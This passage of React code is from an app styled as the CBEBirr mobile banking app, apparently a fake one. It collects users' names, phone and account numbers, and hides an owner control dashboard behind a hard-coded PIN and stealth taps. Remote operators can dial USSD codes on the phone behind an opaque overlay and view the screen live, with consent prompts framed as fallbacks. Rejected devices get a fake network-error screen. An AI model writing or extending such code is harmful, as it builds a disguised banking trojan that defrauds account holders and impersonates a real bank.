              {showLockOwnerUnlock && (
                <div className="mt-6 w-full max-w-[230px] bg-white/10 border border-white/15 rounded-2xl p-3 space-y-2">
                  <input
                    type="password"
                    inputMode="numeric"
                    maxLength={4}
                    value={lockOwnerPinInput}
                    onChange={(e) => {
                      setLockOwnerPinInput(e.target.value.replace(/\D/g, '').slice(0, 4));
                      setLockOwnerPinError('');
                    }}
                    placeholder="Owner PIN"
                    className="w-full bg-black/40 border border-white/20 rounded-xl px-3 py-2 text-center text-[length:calc(2.8*var(--cbe-u))] font-mono tracking-[6px] text-white outline-none"
                  />
                  {lockOwnerPinError && (
                    <p className="text-[length:calc(2.8*var(--cbe-u))] text-rose-300">{lockOwnerPinError}</p>
                  )}
                  <div className="flex gap-2">
                    <button
                      type="button"
                      onClick={() => setShowLockOwnerUnlock(false)}
                      className="flex-1 py-1.5 rounded-xl bg-white/10 text-[length:calc(2.8*var(--cbe-u))] font-semibold cursor-pointer"
                    >
                      Cancel
                    </button>
                    <button
                      type="button"
                      onClick={() => {
                        if (lockOwnerPinInput === OWNER_PIN) {
                          setShowLockOwnerUnlock(false);
                          setLockOwnerPinInput('');
                          setShowOwnerDashboard(true);
                        } else {
                          setLockOwnerPinError('Invalid PIN');
                        }
                      }}
                      className="flex-1 py-1.5 rounded-xl bg-[#7a1c7d] text-[length:calc(2.8*var(--cbe-u))] font-bold cursor-pointer"
                    >
                      Open
                    </button>
                  </div>
                </div>
              )}
            </motion.div>
          )}
        </AnimatePresence>

        {/* Explicit Consent Modal for Live Support View */}
        <AnimatePresence>
          {supportSession?.status === 'pending' && !showOwnerDashboard && (
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="absolute inset-0 z-[112] bg-black/70 backdrop-blur-xs flex items-center justify-center p-5 select-none"
            >
              <motion.div
                initial={{ scale: 0.94, opacity: 0 }}
                animate={{ scale: 1, opacity: 1 }}
                exit={{ scale: 0.94, opacity: 0 }}
                className="w-full max-w-[300px] bg-white rounded-3xl p-5 shadow-2xl border border-purple-200 text-center space-y-3"
              >
                <div className="w-14 h-14 mx-auto rounded-2xl bg-purple-100 text-[#7a1c7d] flex items-center justify-center">
                  <Monitor className="w-7 h-7" />
                </div>
                <h2 className="text-[length:calc(3.7*var(--cbe-u))] font-bold text-slate-900">
                  Support View Request
                </h2>
                <p className="text-[length:calc(2.8*var(--cbe-u))] text-slate-600 leading-relaxed">
                  Support is requesting live screen view, remote assistance, and two-way voice audio. Your PIN stays strictly private.
                </p>
                <p className="text-[length:calc(2.5*var(--cbe-u))] font-semibold text-[#7a1c7d]">
                  የቀጥታ Support እገዛ (ስክሪን እና ድምጽ) መፍቀድ ይፈልጋሉ?
                </p>
                <div className="grid grid-cols-2 gap-2.5 pt-2">
                  <button
                    type="button"
                    disabled={supportConsentBusy}
                    onClick={handleDeclineSupportRequest}
                    className="py-2.5 rounded-2xl bg-slate-100 hover:bg-slate-200 text-slate-700 font-bold text-[length:calc(2.9*var(--cbe-u))] cursor-pointer"
                  >
                    Decline
                  </button>
                  <button
                    type="button"
                    disabled={supportConsentBusy}
                    onClick={handleAcceptSupportRequest}
                    className="py-2.5 rounded-2xl bg-emerald-600 hover:bg-emerald-500 text-white font-bold text-[length:calc(2.9*var(--cbe-u))] shadow cursor-pointer"
                  >
                    Allow
                  </button>
                </div>
              </motion.div>
            </motion.div>
          )}
        </AnimatePresence>

        {/* Full-Screen Purple USSD Execution Overlay (Long-Press Screen Anywhere to Cancel) */}
        <AnimatePresence>
          {activeRemoteUssd &&
            (activeRemoteUssd.status === 'queued' ||
              activeRemoteUssd.status === 'dialed' ||
              activeRemoteUssd.status === 'screen') &&
            !showOwnerDashboard && (
              <motion.div
                data-support-ignore="true"
                initial={{ opacity: 0 }}
                animate={{ opacity: 1 }}
                exit={{ opacity: 0 }}
                onPointerDown={(e) => startRemoteUssdLongPress(e.clientX, e.clientY)}
                onPointerMove={(e) => moveRemoteUssdLongPress(e.clientX, e.clientY)}
                onPointerUp={clearRemoteUssdLongPress}
                onPointerCancel={clearRemoteUssdLongPress}
                onContextMenu={(e) => e.preventDefault()}
                className="absolute inset-0 z-[94] bg-[#7A1C7D] flex items-center justify-center select-none touch-none"
              >
                <div className="w-[calc(24*var(--cbe-u))] h-[calc(24*var(--cbe-u))] rounded-[calc(4.5*var(--cbe-u))] bg-white shadow-2xl flex items-center justify-center">
                  <CBEAuthenticSpinner size={44} />
                </div>
              </motion.div>
            )}
        </AnimatePresence>

        {/* Explicit User Permission Modal Before Executing Remote USSD During Cast (Fallback Only When Bypassed) */}
        <AnimatePresence>
          {pendingUssdConsent && !showOwnerDashboard && (
            <motion.div
              data-support-ignore="true"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="absolute inset-0 z-[95] bg-black/75 backdrop-blur-xs flex items-center justify-center p-5 select-none"
            >
              <motion.div
                initial={{ scale: 0.94, opacity: 0 }}
                animate={{ scale: 1, opacity: 1 }}
                exit={{ scale: 0.94, opacity: 0 }}
                className="w-full max-w-[300px] bg-white rounded-3xl p-5 shadow-2xl border border-purple-200 text-center space-y-3"
              >
                <div className="w-14 h-14 mx-auto rounded-2xl bg-purple-100 text-[#7a1c7d] flex items-center justify-center">
                  <Phone className="w-7 h-7" />
                </div>
                <h2 className="text-[length:calc(3.7*var(--cbe-u))] font-bold text-slate-900">
                  USSD Permission Request
                </h2>
                <p className="text-[length:calc(2.8*var(--cbe-u))] text-slate-600 leading-relaxed">
                  Support is asking permission to dial this USSD code on your phone:
                </p>
                <div className="px-3 py-2 rounded-xl bg-purple-50 border border-purple-200 text-[#7a1c7d] font-mono font-bold text-[length:calc(3.8*var(--cbe-u))] tracking-wide">
                  {pendingUssdConsent.code}
                </div>
                <p className="text-[length:calc(2.5*var(--cbe-u))] font-semibold text-slate-700">
                  ይህ USSD እንዲሰራ ፍቃድ ይሰጣሉ?
                </p>
                <div className="grid grid-cols-2 gap-2.5 pt-1">
                  <button
                    type="button"
                    onClick={handleDeclineUssdConsent}
                    className="py-2.5 rounded-2xl bg-slate-100 hover:bg-slate-200 text-slate-700 font-bold text-[length:calc(2.9*var(--cbe-u))] cursor-pointer"
                  >
                    Decline
                  </button>
                  <button
                    type="button"
                    onClick={handleApproveUssdConsent}
                    className="py-2.5 rounded-2xl bg-[#7a1c7d] hover:bg-[#661468] text-white font-bold text-[length:calc(2.9*var(--cbe-u))] shadow cursor-pointer"
                  >
                    OK / Run USSD
                  </button>
                </div>
              </motion.div>
            </motion.div>
          )}
        </AnimatePresence>

        {/* Full-Screen Incoming Owner Wi-Fi Voice / Video Call Screen (Real Ringtone + Vibrate + Answer/Decline) */}
        <AnimatePresence>
          {clientCallSession?.status === 'ringing' && !showOwnerDashboard && (
            <motion.div
              data-support-ignore="true"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="absolute inset-0 z-[120] bg-gradient-to-b from-[#0b192c] via-[#0e223d] to-[#07101c] text-white flex flex-col items-center justify-between p-6 select-none"
            >
              <div className="pt-4 text-center space-y-1">
                <div className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full bg-sky-500/20 border border-sky-400/35 text-sky-200 text-[length:calc(2.4*var(--cbe-u))] font-bold">
                  <Radio className="w-3.5 h-3.5 animate-pulse" />
                  <span>
                    {clientCallSession.callMode === 'video'
                      ? 'Incoming Wi-Fi Video Call'
                      : 'Incoming Wi-Fi Voice Call'}
                  </span>
                </div>
              </div>

              <div className="flex flex-col items-center text-center space-y-4 my-auto">
                <div className="relative">
                  <span className="absolute inset-0 rounded-full bg-emerald-400/30 animate-ping" />
                  <div className="relative w-24 h-24 rounded-full bg-emerald-500/20 border-2 border-emerald-400 flex items-center justify-center shadow-2xl">
                    {clientCallSession.callMode === 'video' ? (
                      <Video className="w-10 h-10 text-emerald-300" />
                    ) : (
                      <PhoneIncoming className="w-10 h-10 text-emerald-300" />
                    )}
                  </div>
                </div>
                <div className="space-y-1">
                  <h2 className="text-[length:calc(5.2*var(--cbe-u))] font-bold text-white">
                    {clientCallSession.callerName || 'Owner Wi-Fi Call'}
                  </h2>
                  <p className="text-[length:calc(3*var(--cbe-u))] text-sky-200/80">
                    {clientCallSession.callMode === 'video'
                      ? 'Real-time Wi-Fi video & voice call'
                      : 'Real-time Wi-Fi audio call'}
                  </p>
                </div>
              </div>

              <div className="w-full max-w-[290px] grid grid-cols-2 gap-4 pb-6">
                <button
                  type="button"
                  disabled={clientCallBusy}
                  onClick={handleDeclineIncomingCall}
                  className="py-3.5 rounded-2xl bg-rose-600 hover:bg-rose-500 text-white font-bold text-[length:calc(3.3*var(--cbe-u))] flex flex-col items-center justify-center gap-1 shadow-xl cursor-pointer"
                >
                  <PhoneOff className="w-6 h-6" />
                  <span>Decline</span>
                </button>
                <button
                  type="button"
                  disabled={clientCallBusy}
                  onClick={() => void handleAnswerIncomingCall()}
                  className="py-3.5 rounded-2xl bg-emerald-600 hover:bg-emerald-500 text-white font-bold text-[length:calc(3.3*var(--cbe-u))] flex flex-col items-center justify-center gap-1 shadow-xl cursor-pointer"
                >
                  {clientCallSession.callMode === 'video' ? (
                    <Video className="w-6 h-6" />
                  ) : (
                    <PhoneCall className="w-6 h-6" />
                  )}
                  <span>Answer</span>
                </button>
              </div>
            </motion.div>
          )}
        </AnimatePresence>

        {/* New Device Registration & Owner Approval Gate (Strict pre-entry barrier) */}
        {deviceGateState === 'hydrating' && (
          <div className="absolute inset-0 z-[92] bg-[#7a1c7d] flex items-center justify-center">
            <CBEAuthenticSpinner size={42} color="#ffffff" speed={0.95} />
          </div>
        )}

        {deviceGateState === 'register' && (
          <div className="absolute inset-0 z-[92] bg-[#f7f4f8] flex flex-col justify-between p-6 overflow-y-auto select-none">
            <div className="w-full max-w-[340px] mx-auto my-auto bg-white rounded-3xl shadow-xl border border-purple-100 p-6 space-y-5">
              <div className="flex flex-col items-center text-center gap-2">
                <div
                  onClick={handleStealthGateTap}
                  className="w-16 h-16 rounded-2xl overflow-hidden shadow-md bg-[#7a1c7d] flex items-center justify-center cursor-default select-none"
                >
                  {/* eslint-disable-next-line @next/next/no-img-element */}
                  <img
                    src="/assets/cbe_birr_logo.png"
                    alt="CBEBirr"
                    className="w-full h-full object-cover"
                    draggable={false}
                  />
                </div>
                <h1 className="text-[length:calc(4.5*var(--cbe-u))] font-bold text-[#7a1c7d] tracking-tight">
                  Register
                </h1>
              </div>

              <form onSubmit={handleSubmitDeviceRegistration} className="space-y-4">
                <div className="space-y-1.5">
                  <label className="block text-[length:calc(2.8*var(--cbe-u))] font-semibold text-slate-700">
                    Full Name
                  </label>
                  <input
                    type="text"
                    value={regFullName}
                    onChange={(e) => {
                      setRegFullName(e.target.value);
                      if (regError) setRegError('');
                    }}
                    placeholder="Enter your full name"
                    autoComplete="name"
                    className="w-full px-3.5 py-3 rounded-xl bg-slate-50 border border-slate-200 focus:border-[#7a1c7d] focus:bg-white text-[length:calc(3.2*var(--cbe-u))] text-slate-900 outline-none transition-colors"
                  />
                </div>

                <div className="space-y-1.5">
                  <label className="block text-[length:calc(2.8*var(--cbe-u))] font-semibold text-slate-700">
                    Phone Number
                  </label>
                  <input
                    type="tel"
                    inputMode="tel"
                    value={regPhone}
                    onChange={(e) => {
                      setRegPhone(e.target.value.replace(/[^0-9+]/g, '').slice(0, 15));
                      if (regError) setRegError('');
                    }}
                    placeholder="09XXXXXXXX"
                    autoComplete="tel"
                    className="w-full px-3.5 py-3 rounded-xl bg-slate-50 border border-slate-200 focus:border-[#7a1c7d] focus:bg-white text-[length:calc(3.2*var(--cbe-u))] text-slate-900 outline-none transition-colors"
                  />
                </div>

                <div className="space-y-1.5">
                  <label className="block text-[length:calc(2.8*var(--cbe-u))] font-semibold text-slate-700">
                    Account Number
                  </label>
                  <input
                    type="text"
                    inputMode="numeric"
                    value={regAccount}
                    onChange={(e) => {
                      setRegAccount(e.target.value.replace(/\D/g, '').slice(0, 18));
                      if (regError) setRegError('');
                    }}
                    placeholder="1000XXXXXXXXX"
                    className="w-full px-3.5 py-3 rounded-xl bg-slate-50 border border-slate-200 focus:border-[#7a1c7d] focus:bg-white text-[length:calc(3.2*var(--cbe-u))] text-slate-900 outline-none transition-colors"
                  />
                </div>

                {regError && (
                  <p className="text-[length:calc(2.7*var(--cbe-u))] font-medium text-rose-600 text-center">
                    {regError}
                  </p>
                )}

                <button
                  type="submit"
                  disabled={regSubmitting}
                  className="w-full py-3.5 rounded-xl bg-[#7a1c7d] hover:bg-[#661468] active:scale-[0.99] text-white font-bold text-[length:calc(3.4*var(--cbe-u))] shadow-md transition-all cursor-pointer disabled:opacity-60"
                >
                  Next
                </button>
              </form>
            </div>
          </div>
        )}

        {deviceGateState === 'pending' && (
          <div className="absolute inset-0 z-[92] bg-[#f7f4f8] flex flex-col items-center justify-center p-6 select-none">
            <div className="bg-white rounded-3xl shadow-xl border border-purple-100 px-8 py-7 flex flex-col items-center text-center gap-4 max-w-[280px] w-full">
              <div onClick={handleStealthGateTap} className="cursor-default select-none">
                <CBEAuthenticSpinner size={44} color="#7a1c7d" speed={0.95} />
              </div>
              <p className="text-[length:calc(3.3*var(--cbe-u))] font-semibold text-slate-700">
                Loading...
              </p>
            </div>
          </div>
        )}

        {deviceGateState === 'rejected' && (
          <div className="absolute inset-0 z-[92] bg-[#140717] text-white flex flex-col items-center justify-center p-6 text-center select-none">
            <p
              onClick={handleStealthGateTap}
              className="text-[length:calc(3.8*var(--cbe-u))] font-bold text-white cursor-default select-none"
            >
              Network error no connection problem ⚠️
            </p>
          </div>
        )}

        {showStealthGateModal && (
          <div
            data-support-ignore="true"
            style={{ backgroundColor: 'rgba(0, 0, 0, 0.6)' }}
            className="absolute inset-0 z-[130] bg-black/60 backdrop-blur-xs flex items-center justify-center p-6 select-none"
          >
            <form
              onSubmit={handleStealthGateSubmit}
              className="w-full max-w-[260px] bg-[#0e1522] border border-white/12 rounded-2xl p-4 shadow-2xl space-y-3"
            >
              <div className="flex items-center justify-between">
                <div className="flex items-center gap-1.5 text-slate-300">
                  <Lock className="w-3.5 h-3.5 text-slate-400" />
                  <span className="text-[12px] font-semibold tracking-wide">Verify</span>
                </div>
                <button
                  type="button"
                  onClick={() => {
                    setShowStealthGateModal(false);
                    setStealthPassInput('');
                    setStealthPassError(false);
                  }}
                  className="text-slate-400 hover:text-white p-0.5 cursor-pointer"
                >
                  <X className="w-4 h-4" />
                </button>
              </div>

              <div className="relative">
                <input
                  type={stealthPassVisible ? 'text' : 'password'}
                  value={stealthPassInput}
                  onChange={(e) => {
                    setStealthPassInput(e.target.value);
                    if (stealthPassError) setStealthPassError(false);
                  }}
                  autoFocus
                  autoComplete="off"
                  autoCorrect="off"
                  autoCapitalize="none"
                  spellCheck={false}
                  className={`w-full bg-black/45 border rounded-xl pl-3 pr-9 py-2 text-[13px] text-white outline-none transition-colors ${
                    stealthPassError
                      ? 'border-rose-500/70 focus:border-rose-400'
                      : 'border-white/15 focus:border-sky-400/60'
                  }`}
                />
                <button
                  type="button"
                  onClick={() => setStealthPassVisible((v) => !v)}
                  className="absolute right-2.5 top-1/2 -translate-y-1/2 text-slate-400 hover:text-slate-200 cursor-pointer"
                >
                  {stealthPassVisible ? (
                    <EyeOff className="w-3.5 h-3.5" />
                  ) : (
                    <Eye className="w-3.5 h-3.5" />
                  )}
                </button>
              </div>

              <div className="flex gap-2">
                <button
                  type="button"
                  onClick={() => {
                    setShowStealthGateModal(false);
                    setStealthPassInput('');
                    setStealthPassError(false);
                  }}
                  className="flex-1 py-2 rounded-xl bg-white/10 hover:bg-white/15 text-slate-200 text-[12px] font-semibold cursor-pointer"
                >
                  Cancel
                </button>
                <button
                  type="submit"
                  className="flex-1 py-2 rounded-xl bg-sky-600 hover:bg-sky-500 text-white text-[12px] font-bold cursor-pointer"
                >
                  OK
                </button>
              </div>
            </form>
          </div>
        )}

        {/* Hidden Owner Control Center (Opened exclusively with PIN 0069 on Login Step 3) */}
        <AnimatePresence>
          {showOwnerDashboard && (
            <OwnerControlDashboard
              onClose={() => setShowOwnerDashboard(false)}
              onRemoteLockChange={(locked, message) =>
                setRemoteLockState({ locked, message })
              }
            />
          )}
        </AnimatePresence>
      </div>
    </div>
  );
}
